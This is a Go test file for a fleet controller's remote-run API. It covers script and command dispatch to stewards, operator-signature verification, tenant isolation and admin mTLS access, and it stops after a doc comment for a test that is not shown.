// SPDX-License-Identifier: AGPL-3.0-only
// Copyright 2026 Jordan Ritz
package api

import (
	"bytes"
	"context"
	"crypto/rand"
	"crypto/sha256"
	"crypto/x509"
	"database/sql"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"sync"
	"sync/atomic"
	"testing"
	"time"

	"github.com/stretchr/testify/assert"
	"github.com/stretchr/testify/require"

	"github.com/gorilla/mux"
	"gopkg.in/yaml.v3"

	_ "modernc.org/sqlite"

	configsignature "github.com/cfgis/cfgms/features/config/signature"
	"github.com/cfgis/cfgms/features/controller/fleet"
	controllerrun "github.com/cfgis/cfgms/features/controller/run"
	scriptmodule "github.com/cfgis/cfgms/features/modules/stdlib/script"
	"github.com/cfgis/cfgms/features/tenant"
	"github.com/cfgis/cfgms/pkg/cert"
	"github.com/cfgis/cfgms/pkg/ctxkeys"
	"github.com/cfgis/cfgms/pkg/operatorpayload"
	"github.com/cfgis/cfgms/pkg/session"
	business "github.com/cfgis/cfgms/pkg/storage/interfaces/business"
	cfgconfig "github.com/cfgis/cfgms/pkg/storage/interfaces/config"
	pkgtesting "github.com/cfgis/cfgms/pkg/testing"
)

// testBlastRadiusPolicyStore is a real in-memory BlastRadiusPolicyStore (Issue #3698),
// mirroring testAssurancePolicyStore's shape (assurance_resolve_test.go) — a genuine
// implementation of the interface, not a mock.
type testBlastRadiusPolicyStore struct {
	mu       sync.RWMutex
	policies map[string]*business.BlastRadiusPolicy
}

func newTestBlastRadiusPolicyStore() *testBlastRadiusPolicyStore {
	return &testBlastRadiusPolicyStore{policies: make(map[string]*business.BlastRadiusPolicy)}
}

func (s *testBlastRadiusPolicyStore) GetPolicy(_ context.Context, tenantID string) (*business.BlastRadiusPolicy, error) {
	s.mu.RLock()
	defer s.mu.RUnlock()
	if p, ok := s.policies[tenantID]; ok {
		cp := *p
		return &cp, nil
	}
	return &business.BlastRadiusPolicy{TenantID: tenantID, MaxTargets: nil}, nil
}

func (s *testBlastRadiusPolicyStore) SetPolicy(_ context.Context, p *business.BlastRadiusPolicy) error {
	s.mu.Lock()
	defer s.mu.Unlock()
	cp := *p
	s.policies[p.TenantID] = &cp
	return nil
}

// withPrincipal injects a principal + its tenant into the request context exactly
// as authenticationMiddleware does for an mTLS admin cert (Issue #1990), including
// the TenantScope authenticationMiddleware sets alongside it (Issue #4316/#4334,
// #4335) — an empty TenantID is treated as root scope, mirroring
// scopeForVerifiedAdminCert, tenant scope otherwise. Without this, a handler
// that switched from the legacy TenantID string to isAuthorizedForTenant (or to
// reading TenantScope directly) sees every test caller as unset-scope and fails
// closed, even though p.TenantID says the caller is authorized.
func withPrincipal(req *http.Request, p *Principal) *http.Request {
	ctx := context.WithValue(req.Context(), principalContextKey, p)
	ctx = context.WithValue(ctx, ctxkeys.TenantID, fixtureCallerTenant(p.TenantID))
	ctx = context.WithValue(ctx, ctxkeys.TenantScopeKey, scopeForVerifiedAdminCert(p.TenantID))
	return req.WithContext(ctx)
}

// postRunWithPrincipal calls a run handler directly with the given principal +
// its tenant injected into the request context, exactly as authenticationMiddleware
// would for an mTLS admin cert. An X-API-Key request always carries a tenant, so it
// cannot reproduce the admin-mTLS global-scope (empty-tenant) path — Issue #1990.
func postRunWithPrincipal(t *testing.T, handler http.HandlerFunc, path string, p *Principal, body interface{}) *httptest.ResponseRecorder {
	t.Helper()
	b, err := json.Marshal(body)
	require.NoError(t, err)
	req := httptest.NewRequest(http.MethodPost, path, bytes.NewReader(b))
	req.Header.Set("Content-Type", "application/json")
	ctx := context.WithValue(req.Context(), principalContextKey, p)
	ctx = context.WithValue(ctx, ctxkeys.TenantID, fixtureCallerTenant(p.TenantID))
	ctx = context.WithValue(ctx, ctxkeys.TenantScopeKey, scopeForVerifiedAdminCert(p.TenantID))
	req = req.WithContext(ctx)
	rec := httptest.NewRecorder()
	handler(rec, req)
	return rec
}

// ---- test helpers -----------------------------------------------------------

// staticRunFleetQuery is a real FleetQuery implementation that returns a fixed
// set of stewards. It is NOT a mock — it satisfies the fleet.FleetQuery interface.
type staticRunFleetQuery struct {
	results []fleet.StewardResult
}

func (q *staticRunFleetQuery) Search(_ context.Context, _ fleet.Filter) ([]fleet.StewardResult, error) {
	return q.results, nil
}

func (q *staticRunFleetQuery) Count(_ context.Context, _ fleet.Filter) (int, error) {
	return len(q.results), nil
}

// newTestRunManager creates a run.Manager backed by an in-memory SQLite database.
func newTestRunManager(t *testing.T) *controllerrun.Manager {
	t.Helper()

	db, err := sql.Open("sqlite", ":memory:")
	require.NoError(t, err)
	t.Cleanup(func() { _ = db.Close() })

	store := controllerrun.NewRunStoreSQL(db)
	require.NoError(t, store.Init(context.Background()))

	return controllerrun.NewManager(store, nil)
}

// newTestRunQueue creates a real ExecutionQueue backed by an in-memory store.
// Registers cleanup via t so the queue's maintenance goroutine is stopped.
func newTestRunQueue(t *testing.T) *scriptmodule.ExecutionQueue {
	t.Helper()
	return newTestRunQueueWithLibrary(t, nil)
}

// newTestRunQueueWithLibrary is newTestRunQueue over the tenant script library its
// pinned executions are prepared from.
func newTestRunQueueWithLibrary(t *testing.T, library scriptmodule.ScriptRepository) *scriptmodule.ExecutionQueue {
	t.Helper()
	monitor := scriptmodule.NewExecutionMonitor()
	queue := scriptmodule.NewExecutionQueue(monitor, 0, nil, library, 0)
	t.Cleanup(queue.Stop)
	return queue
}

// setupRunServer creates a test server wired with a run manager, execution queue,
// and a fleet query returning the given stewards.
func setupRunServer(t *testing.T, stewards []fleet.StewardResult) (*Server, *controllerrun.Manager, *scriptmodule.ExecutionQueue) {
	t.Helper()
	server := setupTestServer(t)

	library, err := scriptmodule.NewTenantScriptRepository(pkgtesting.SetupTestStorage(t).GetConfigStore())
	require.NoError(t, err)
	server.SetScriptRepository(library)

	manager := newTestRunManager(t)
	queue := newTestRunQueueWithLibrary(t, library)

	server.SetRunManager(manager, queue)
	// ADR-031 Decision 3, Issue #3764: run synthesis and enforceExecTenantScope now
	// share the single fleetQuery field (retires the Issue #3495 clusterFleetQuery
	// split). Overridden here so the static steward fixtures reach both code paths.
	static := &staticRunFleetQuery{results: stewards}
	server.fleetQuery = static

	// Issue #3694: operator-signature verification for POST /runs/command now runs
	// unconditionally (no longer gated on SecurityProfilePublicBeta), so every test
	// that dispatches an inline command needs a working cert manager to verify
	// against — wire one here rather than per-test.
	server.certManager = newTLSTestCertManager(t)

	return server, manager, queue
}

// runLibrary is the tenant script library setupRunServer wired into the server and the queue.
func runLibrary(t *testing.T, server *Server) *scriptmodule.TenantScriptRepository {
	t.Helper()
	library, ok := server.scriptRepo.(*scriptmodule.TenantScriptRepository)
	require.True(t, ok, "the run server must hold a tenant script library")
	return library
}

// storeRunScript stores one version of script id in the tenant's library, declaring
// the given parameters, and returns it as the library reads it back (with its
// content hash). The first version of an id is created, a later one is added.
func storeRunScript(t *testing.T, server *Server, tenantID, id, version, content string, params ...scriptmodule.ScriptParameter) *scriptmodule.VersionedScript {
	t.Helper()
	v, err := scriptmodule.ParseVersion(version)
	require.NoError(t, err)
	vs := &scriptmodule.VersionedScript{
		Metadata: &scriptmodule.ScriptMetadata{
			ID: id, Name: id, Version: v, Shell: scriptmodule.ShellBash,
			Platform: []string{"linux"}, Parameters: params,
		},
		Content:   content,
		Signature: &scriptmodule.ScriptSignature{Algorithm: "rsa-sha256", Signature: "c2ln", PublicKey: "pem"},
	}
	tenantLib, err := runLibrary(t, server).ForTenant(tenantID)
	require.NoError(t, err)
	if _, getErr := tenantLib.Get(id, ""); getErr != nil {
		require.NoError(t, tenantLib.Create(vs))
	} else {
		require.NoError(t, tenantLib.Update(vs))
	}
	stored, err := tenantLib.Get(id, version)
	require.NoError(t, err)
	return stored
}

// seedOperatorAccount makes accountID an enabled account holding operator-payload:sign
// (grant true) or nothing (grant false), persisted and cached the way a created account is, so
// the controller's binding check finds it. It returns the account.
func seedOperatorAccount(t *testing.T, server *Server, accountID string, grant bool) *account {
	t.Helper()
	acct := &account{ID: accountID, Username: "user-" + accountID, TenantID: "test-tenant", CreatedAt: time.Now()}
	if grant {
		acct.Permissions = []string{OperatorPayloadSignGrant}
	}
	require.NoError(t, server.persistAccount(context.Background(), acct, "test"))
	server.cacheAccount(acct)
	return acct
}

// boundSigningMarker is the template modifier handleRequestSigningCredential applies: the
// payload-signing marker plus the binding to accountID.
func boundSigningMarker(accountID string) func(*x509.Certificate) {
	return payloadSigningTemplateModifier(accountID)
}

// signedOperatorEnvelopeFields signs content as an operator envelope bound to
// targets and returns the request-body fields handlePostRunCommand requires
// unconditionally (Issue #3694): signature, targets, nonce, expires_at. The operator
// cert is issued by server's own certManager so it chains to the CA the controller
// verifies against, carries the payload-signing marker, and is bound to principalID's
// account — the account is created, holding operator-payload:sign, when it does not
// exist yet, so a request authenticated as that principal passes the binding check.
//
// Payload-signing marker, not admin (Issue #3696): validatePublicBetaCommandSignature
// requires the same credential type cfg now signs with and the steward now verifies on
// delivery. Minting an admin-marked cert here would let a controller-side regression
// pass CI while the real end-to-end path is inoperable. Test files are exempt from
// SetPayloadSigningMarker's restricted-caller allow-list
// (TestSetPayloadSigningMarker_Architecture).
func signedOperatorEnvelopeFields(t *testing.T, server *Server, principalID string, content []byte, shell string, targets []string) map[string]interface{} {
	t.Helper()
	if acct, err := server.getAccountByID(context.Background(), principalID); err != nil || acct == nil {
		seedOperatorAccount(t, server, principalID, true)
	}
	return signedOperatorEnvelopeFieldsWithMarker(t, server, content, shell, targets, boundSigningMarker(principalID))
}

// signedOperatorEnvelopeFieldsWithMarker is signedOperatorEnvelopeFields with the
// issued operator cert's marker under test control, so the negative case (an
// admin-bundle-shaped credential, or one bound to another account) can be driven through
// the real request path.
func signedOperatorEnvelopeFieldsWithMarker(t *testing.T, server *Server, content []byte, shell string, targets []string, marker func(*x509.Certificate)) map[string]interface{} {
	t.Helper()
	require.NotNil(t, server.certManager, "test server must have a certManager to sign an operator envelope")

	operator, err := server.certManager.GenerateClientCertificate(&cert.ClientCertConfig{
		CommonName:       "test-operator",
		ValidityDays:     1,
		KeySize:          2048,
		ClientID:         "test-operator",
		TemplateModifier: marker,
	})
	require.NoError(t, err)

	nonceBytes := make([]byte, 16)
	_, err = rand.Read(nonceBytes)
	require.NoError(t, err)

	envelope := operatorpayload.Envelope{
		Content:   content,
		Shell:     shell,
		Targets:   targets,
		Nonce:     hex.EncodeToString(nonceBytes),
		ExpiresAt: time.Now().Add(5 * time.Minute),
	}
	canonical, err := operatorpayload.CanonicalBytes(envelope)
	require.NoError(t, err)

	signer, err := configsignature.NewSigner(&configsignature.SignerConfig{
		PrivateKeyPEM:  operator.PrivateKeyPEM,
		CertificatePEM: operator.CertificatePEM,
	})
	require.NoError(t, err)
	signedContent, err := signer.Sign(canonical)
	require.NoError(t, err)

	return map[string]interface{}{
		"signature": map[string]interface{}{
			"algorithm":  string(signedContent.Algorithm),
			"value":      signedContent.Signature,
			"public_key": string(operator.CertificatePEM),
		},
		"targets":    envelope.Targets,
		"nonce":      envelope.Nonce,
		"expires_at": envelope.ExpiresAt.UTC().Format(time.RFC3339),
	}
}

// withEnvelopeFields merges signedOperatorEnvelopeFields' output into a request body
// map, for tests that build their body inline.
func withEnvelopeFields(body map[string]interface{}, envelopeFields map[string]interface{}) map[string]interface{} {
	for k, v := range envelopeFields {
		body[k] = v
	}
	return body
}

// runPrincipal returns a Strong-assurance principal holding exactly the given
// permissions, for the given tenant. steward:execute-scripts requires
// AssuranceStrong as of Issue #3687, so a Machine-assurance API-key principal can
// no longer reach POST/DELETE /runs/* — postRunScript, postRunCommand and deleteRun
// present this principal through requirePermission directly instead of X-API-Key.
// Strong assurance is safe to use unconditionally here even for negative-permission
// tests: hasPermission is checked before the assurance floor, so a principal missing
// the relevant permission still gets 403 regardless of its assurance level.
func runPrincipal(id string, perms []string, tenantID string) *Principal {
	return &Principal{ID: id, Assurance: session.AssuranceStrong, Permissions: perms, TenantID: tenantID, AccountBound: true}
}

// postRunScript sends POST /api/v1/runs/script through the same
// requirePermission("steward","execute-scripts") gate routes_runs.go registers.
func postRunScript(t *testing.T, server *Server, principal *Principal, body interface{}) *httptest.ResponseRecorder {
	t.Helper()
	b, err := json.Marshal(body)
	require.NoError(t, err)
	req := httptest.NewRequest(http.MethodPost, "/api/v1/runs/script", bytes.NewReader(b))
	req.Header.Set("Content-Type", "application/json")
	req = withPrincipal(req, principal)
	req.Header.Set(presenceTokenHeader, mintPresenceTokenFor(t, server, principal.ID, req, "steward:execute-scripts"))
	return serveOnRoute(server, http.MethodPost, "/api/v1/runs/script", "steward", "execute-scripts", http.HandlerFunc(server.handlePostRunScript), req)
}

// postRunCommand sends POST /api/v1/runs/command through the same
// requirePermission("steward","execute-scripts") gate routes_runs.go registers.
func postRunCommand(t *testing.T, server *Server, principal *Principal, body interface{}) *httptest.ResponseRecorder {
	t.Helper()
	b, err := json.Marshal(body)
	require.NoError(t, err)
	req := httptest.NewRequest(http.MethodPost, "/api/v1/runs/command", bytes.NewReader(b))
	req.Header.Set("Content-Type", "application/json")
	req = withPrincipal(req, principal)
	return serveOnRoute(server, http.MethodPost, "/api/v1/runs/command", "steward", "execute-scripts", http.HandlerFunc(server.handlePostRunCommand), req)
}

// getRun sends GET /api/v1/runs/{runID}. steward:read-scripts is unaffected by
// Issue #3687, so this keeps going through the router with an X-API-Key credential.
func getRun(t *testing.T, server *Server, apiKey, runID string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodGet, "/api/v1/runs/"+runID, nil)
	req.Header.Set("X-API-Key", apiKey)
	rec := httptest.NewRecorder()
	server.router.ServeHTTP(rec, req)
	return rec
}

// getRunJobs sends GET /api/v1/runs/{runID}/jobs. steward:read-scripts is
// unaffected by Issue #3687, so this keeps going through the router with an
// X-API-Key credential.
func getRunJobs(t *testing.T, server *Server, apiKey, runID string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodGet, "/api/v1/runs/"+runID+"/jobs", nil)
	req.Header.Set("X-API-Key", apiKey)
	rec := httptest.NewRecorder()
	server.router.ServeHTTP(rec, req)
	return rec
}

// deleteRun sends DELETE /api/v1/runs/{runID} through the same
// requirePermission("steward","execute-scripts") gate routes_runs.go registers.
func deleteRun(t *testing.T, server *Server, principal *Principal, runID string) *httptest.ResponseRecorder {
	t.Helper()
	req := httptest.NewRequest(http.MethodDelete, "/api/v1/runs/"+runID, nil)
	req = withPrincipal(req, principal)
	return serveOnRoute(server, http.MethodDelete, "/api/v1/runs/{run_id}", "steward", "execute-scripts", http.HandlerFunc(server.handleDeleteRun), req)
}

// ---- [REQUIRED TEST] POST /api/v1/runs/script fan-out ----------------------

// TestPostRunScript_TwoStewardFanout verifies that POST /api/v1/runs/script with
// two matching stewards creates exactly two JobRecords and two QueuedExecutions,
// each carrying workflow_run_id in metadata. This is the primary AC test.
func TestPostRunScript_TwoStewardFanout(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "steward-001", TenantID: "test-tenant"},
		{ID: "steward-002", TenantID: "test-tenant"},
	}
	server, manager, queue := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller", []string{"steward:execute-scripts"}, "test-tenant")
	storeRunScript(t, server, "test-tenant", "deploy", "1.0.0", "echo deploy\n", scriptmodule.ScriptParameter{Name: "env", Type: "string"})

	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "all",
		"script_id":      "deploy",
		"script_version": "1.0.0",
		"params":         map[string]string{"env": "prod"},
	})
	require.Equal(t, http.StatusOK, rec.Code, "expected 200 OK, body: %s", rec.Body.String())

	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	data, ok := resp.Data.(map[string]interface{})
	require.True(t, ok, "response data must be an object")
	runID, ok := data["run_id"].(string)
	require.True(t, ok && runID != "", "response must contain a non-empty run_id")

	// Two JobRecords must exist, one per steward
	jobs, err := manager.ListRunJobs(context.Background(), runID)
	require.NoError(t, err)
	require.Len(t, jobs, 2, "must have two job records — one per matched steward")

	deviceIDs := map[string]bool{}
	for _, j := range jobs {
		assert.Equal(t, runID, j.RunID)
		assert.NotEmpty(t, j.ExecutionID, "each job must have a pre-assigned execution_id")
		deviceIDs[j.DeviceID] = true
	}
	assert.True(t, deviceIDs["steward-001"], "job for steward-001 must exist")
	assert.True(t, deviceIDs["steward-002"], "job for steward-002 must exist")

	// Two QueuedExecutions must exist, each with workflow_run_id in metadata
	exec1 := queue.PeekForDevice("steward-001")
	exec2 := queue.PeekForDevice("steward-002")
	require.Len(t, exec1, 1, "steward-001 must have one queued execution")
	require.Len(t, exec2, 1, "steward-002 must have one queued execution")

	for _, e := range []*scriptmodule.QueuedExecution{exec1[0], exec2[0]} {
		assert.Equal(t, runID, e.Metadata["workflow_run_id"],
			"queued execution must carry workflow_run_id")
		assert.NotEmpty(t, e.Metadata["job_id"], "queued execution must carry job_id")
	}
}

// TestPostRunScript_CrossTenantExplicitID_Forbidden is the [REQUIRED TEST] for
// Issue #4335: a tenant A caller cannot re-run a script against a tenant B
// steward by naming it explicitly via an id: selector.
func TestPostRunScript_CrossTenantExplicitID_Forbidden(t *testing.T) {
	stewards := []fleet.StewardResult{
		{ID: "steward-tenant-b", TenantID: "tenant-b"},
	}
	server, _, _ := setupRunServer(t, stewards)
	execPrincipal := runPrincipal("exec-caller-a", []string{"steward:execute-scripts"}, "tenant-a")

	rec := postRunScript(t, server, execPrincipal, map[string]interface{}{
		"target":         "id:steward-tenant-b",
		"script_id":      "scripts/deploy.sh",
		"script_version": "1.0.0",
	})
	assert.Equal(t, http.StatusForbidden, rec.Code,
		"tenant-a caller must not be able to run a script against tenant-b's steward: %s", rec.Body.String())
}

// ---- [REQUIRED TEST] admin mTLS (empty-tenant) run dispatch (Issue #1990) ---

// TestRunCommand_AdminMTLSEmptyTenant_NotUnauthorized proves the Issue #1990 fix:
// an admin mTLS principal (global scope, TenantID="") can dispatch cfg steward exec.
// Before the fix the early tenantID=="" gate returned 401 before the admin-aware
// logic ran.
func TestRunCommand_AdminMTLSEmptyTenant_NotUnauthorized(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, _ := setupRunServer(t, stewards)

	body := withEnvelopeFields(map[string]interface{}{
		"target":  "id:steward-1",
		"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
		"shell":   "pwsh",
	}, signedOperatorEnvelopeFields(t, server, "cfgms-admin", []byte("hostname"), "pwsh", []string{"steward-1"}))
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		signingAdminPrincipal(), body)

	require.NotEqual(t, http.StatusUnauthorized, rec.Code,
		"admin mTLS principal (empty tenant) must not be rejected as unauthenticated; body: %s", rec.Body.String())
	assert.Equal(t, http.StatusOK, rec.Code, "admin exec should reach run synthesis; body: %s", rec.Body.String())
}

// TestRunCommandRequiresAndPreservesOperatorSignature verifies Issue #3694's
// controller-side AC: operator-signature verification runs unconditionally for
// POST /api/v1/runs/command — regardless of SecurityProfile, not just public-beta —
// and the signed envelope's target/nonce/expiry fields are forwarded to the steward
// unmodified alongside the existing signature metadata.
func TestRunCommandRequiresAndPreservesOperatorSignature(t *testing.T) {
	const content = "hostname"
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, queue := setupRunServer(t, stewards)
	admin := signingAdminPrincipal()

	// Well-formed targets/nonce/expires_at but no signature — isolates the
	// signature-required check from the expires_at parse check.
	unsigned := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", admin, map[string]interface{}{
		"target":     "id:steward-1",
		"content":    base64.StdEncoding.EncodeToString([]byte(content)),
		"shell":      "pwsh",
		"targets":    []string{"steward-1"},
		"nonce":      "unsigned-test-nonce",
		"expires_at": time.Now().Add(5 * time.Minute).UTC().Format(time.RFC3339),
	})
	require.Equal(t, http.StatusBadRequest, unsigned.Code, "body: %s", unsigned.Body.String())
	assert.Contains(t, unsigned.Body.String(), "INVALID_SIGNATURE")
	assert.Empty(t, queue.PeekForDevice("steward-1"), "unsigned command must not reach the execution queue")

	envelopeFields := signedOperatorEnvelopeFields(t, server, "cfgms-admin", []byte(content), "pwsh", []string{"steward-1"})
	signed := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", admin, withEnvelopeFields(map[string]interface{}{
		"target":  "id:steward-1",
		"content": base64.StdEncoding.EncodeToString([]byte(content)),
		"shell":   "pwsh",
	}, envelopeFields))
	require.Equal(t, http.StatusOK, signed.Code, "body: %s", signed.Body.String())

	queued := queue.PeekForDevice("steward-1")
	require.Len(t, queued, 1)
	sig := envelopeFields["signature"].(map[string]interface{})
	assert.Equal(t, sig["algorithm"], queued[0].Metadata["signature_algorithm"])
	assert.Equal(t, sig["value"], queued[0].Metadata["signature_value"])
	assert.Equal(t, sig["public_key"], queued[0].Metadata["signature_public_key"])
	assert.Equal(t, envelopeFields["targets"], queued[0].Metadata["targets"],
		"targets must be forwarded to the steward unmodified")
	assert.Equal(t, envelopeFields["nonce"], queued[0].Metadata["nonce"],
		"nonce must be forwarded to the steward unmodified")
	assert.Equal(t, envelopeFields["expires_at"], queued[0].Metadata["expires_at"],
		"expires_at must be forwarded to the steward unmodified")
}

// TestRunScript_AdminMTLSEmptyTenant_NotUnauthorized is the same guard for run-script.
func TestRunScript_AdminMTLSEmptyTenant_NotUnauthorized(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, _ := setupRunServer(t, stewards)

	body := map[string]interface{}{"target": "all", "script_id": "scripts/check.sh", "script_version": "1.0.0"}
	rec := postRunWithPrincipal(t, server.handlePostRunScript, "/api/v1/runs/script",
		signingAdminPrincipal(), body)

	require.NotEqual(t, http.StatusUnauthorized, rec.Code,
		"admin mTLS principal (empty tenant) must not be rejected; body: %s", rec.Body.String())
	assert.Equal(t, http.StatusBadRequest, rec.Code, "body: %s", rec.Body.String())
	assert.Equal(t, "TENANT_REQUIRED", codeOf(t, rec))
}

// TestRunCommand_NonAdminEmptyTenant_StillUnauthorized guards against regression:
// a non-admin principal with no tenant must remain unauthorized.
func TestRunCommand_NonAdminEmptyTenant_StillUnauthorized(t *testing.T) {
	server, _, _ := setupRunServer(t, nil)

	body := map[string]interface{}{
		"target":  "all",
		"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
		"shell":   "pwsh",
	}
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		&Principal{ID: "scoped-key", Assurance: session.AssuranceMachine, TenantID: ""}, body)

	assert.Equal(t, http.StatusUnauthorized, rec.Code,
		"a non-admin principal with no tenant must remain unauthorized")
}

// TestRunCommand_AdminMarkerOnlyCredential_Rejected locks the controller half of the
// Issue #3696 cutover. The signed ad-hoc path has three enforcement points that must
// agree on one credential type — cfg's signCommandContent, this endpoint, and the
// steward's verifyOperatorCert. While this check still required HasAdminMarker, the
// payload-signing credential cfg sends was rejected here and the admin bundle that
// passed here was rejected at the steward: no certificate on the documented issuance
// path satisfied both, and the whole path was inoperable.
//
// An IssueAdminBundle-shaped credential (AdminMarkerOID, no PayloadSigningMarkerOID)
// is driven through the real POST /runs/command path — same body, same handler, same
// signing as the positive tests — and must be rejected.
func TestRunCommand_AdminMarkerOnlyCredential_Rejected(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, _ := setupRunServer(t, stewards)
	admin := signingAdminPrincipal()

	envelope := signedOperatorEnvelopeFieldsWithMarker(t, server, []byte("hostname"), "pwsh",
		[]string{"steward-1"}, cert.SetAdminMarker)
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", admin,
		withEnvelopeFields(map[string]interface{}{
			"target":  "id:steward-1",
			"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
			"shell":   "pwsh",
		}, envelope))

	require.Equal(t, http.StatusBadRequest, rec.Code,
		"an admin-marked credential without the payload-signing marker must not authorize an operator payload; body: %s", rec.Body.String())
	assert.Contains(t, rec.Body.String(), "invalid operator signature",
		"the refusal is the generic response: it must not name the missing credential type")
	assert.NotContains(t, rec.Body.String(), "payload-signing")
}

// TestRunCommand_PayloadSigningCredential_Accepted is the positive half of the same
// boundary: the credential type `cfg credential request-signing-cert` actually issues
// (PayloadSigningMarkerOID, no AdminMarkerOID — handlers_signing_credential.go) is
// accepted by POST /runs/command. Together with the negative case above, this pins the
// endpoint to the one credential type both other enforcement points now require.
func TestRunCommand_PayloadSigningCredential_Accepted(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, _ := setupRunServer(t, stewards)
	admin := signingAdminPrincipal()

	seedOperatorAccount(t, server, admin.ID, true)
	envelope := signedOperatorEnvelopeFieldsWithMarker(t, server, []byte("hostname"), "pwsh",
		[]string{"steward-1"}, boundSigningMarker(admin.ID))
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", admin,
		withEnvelopeFields(map[string]interface{}{
			"target":  "id:steward-1",
			"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
			"shell":   "pwsh",
		}, envelope))

	require.Equal(t, http.StatusOK, rec.Code,
		"the CSR-issued payload-signing credential must be accepted; body: %s", rec.Body.String())
}

// TestRunLifecycle_AdminMTLSEmptyTenant covers the FULL cfg steward exec lifecycle
// for an admin mTLS principal (Issue #1990): dispatch, then read the run + jobs and
// cancel it. The exec CLI dispatches and then polls GET /runs/{id} for output, so
// fixing only the POST gate would leave exec broken — the GET/DELETE handlers must
// also admit admin principals. Before the full fix those handlers 401'd admins.
func TestRunLifecycle_AdminMTLSEmptyTenant(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "infra-hyperv"}}
	server, _, _ := setupRunServer(t, stewards)
	admin := signingAdminPrincipal()

	// 1. Dispatch (POST) as admin.
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command", admin, withEnvelopeFields(map[string]interface{}{
		"target":  "id:steward-1",
		"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
		"shell":   "pwsh",
	}, signedOperatorEnvelopeFields(t, server, "cfgms-admin", []byte("hostname"), "pwsh", []string{"steward-1"})))
	require.Equal(t, http.StatusOK, rec.Code, "dispatch body: %s", rec.Body.String())
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID, _ := resp.Data.(map[string]interface{})["run_id"].(string)
	require.NotEmpty(t, runID, "dispatch must return a run_id")

	// 2. GET the run as admin (the exec CLI polls this) — must not 401, must find it.
	getReq := withPrincipal(mux.SetURLVars(httptest.NewRequest(http.MethodGet, "/api/v1/runs/"+runID, nil), map[string]string{"run_id": runID}), admin)
	getRec := httptest.NewRecorder()
	server.handleGetRun(getRec, getReq)
	require.Equal(t, http.StatusOK, getRec.Code, "admin GET run must succeed (not 401/404); body: %s", getRec.Body.String())

	// 3. GET the run's jobs as admin — must not 401.
	jobsReq := withPrincipal(mux.SetURLVars(httptest.NewRequest(http.MethodGet, "/api/v1/runs/"+runID+"/jobs", nil), map[string]string{"run_id": runID}), admin)
	jobsRec := httptest.NewRecorder()
	server.handleGetRunJobs(jobsRec, jobsReq)
	require.Equal(t, http.StatusOK, jobsRec.Code, "admin GET jobs must succeed; body: %s", jobsRec.Body.String())

	// 4. DELETE/cancel the run as admin — must not 401 (200 cancel or 409 if already terminal).
	delReq := withPrincipal(mux.SetURLVars(httptest.NewRequest(http.MethodDelete, "/api/v1/runs/"+runID, nil), map[string]string{"run_id": runID}), admin)
	delRec := httptest.NewRecorder()
	server.handleDeleteRun(delRec, delReq)
	require.Contains(t, []int{http.StatusOK, http.StatusConflict}, delRec.Code,
		"admin DELETE must succeed (200) or be already-terminal (409) — never 401/404/5xx; body: %s", delRec.Body.String())
}

// TestGetRun_NonAdminCrossTenant_NotFound guards isolation: a tenant-scoped caller
// cannot read another tenant's run (admin-aware ownership check must not weaken this).
func TestGetRun_NonAdminCrossTenant_NotFound(t *testing.T) {
	stewards := []fleet.StewardResult{{ID: "steward-1", TenantID: "tenant-a"}}
	server, _, _ := setupRunServer(t, stewards)

	// Admin dispatches a run owned by the global/empty tenant.
	rec := postRunWithPrincipal(t, server.handlePostRunCommand, "/api/v1/runs/command",
		signingAdminPrincipal(), withEnvelopeFields(map[string]interface{}{
			"target":  "id:steward-1",
			"content": base64.StdEncoding.EncodeToString([]byte("hostname")),
			"shell":   "pwsh",
		}, signedOperatorEnvelopeFields(t, server, "cfgms-admin", []byte("hostname"), "pwsh", []string{"steward-1"})))
	require.Equal(t, http.StatusOK, rec.Code)
	var resp APIResponse
	require.NoError(t, json.Unmarshal(rec.Body.Bytes(), &resp))
	runID := resp.Data.(map[string]interface{})["run_id"].(string)

	// A tenant-scoped (non-admin) caller from a different tenant must get 404.
	scoped := &Principal{ID: "tenant-b-key", Assurance: session.AssuranceMachine, TenantID: "tenant-b"}
	getReq := withPrincipal(mux.SetURLVars(httptest.NewRequest(http.MethodGet, "/api/v1/runs/"+runID, nil), map[string]string{"run_id": runID}), scoped)
	getRec := httptest.NewRecorder()
	server.handleGetRun(getRec, getReq)
	assert.Equal(t, http.StatusNotFound, getRec.Code, "a scoped caller must not see another tenant's run")
}

// ---- [REQUIRED TEST] GET /api/v1/runs/{run_id}/jobs accuracy ---------------

// TestGetRunJobs_ReturnsCorrectDeviceAndExecutionIDs verifies that
// GET /api/v1/runs/{run_id}/jobs returns each job with the correct device_id and
// execution_id matching what was stored by the synthesis path.
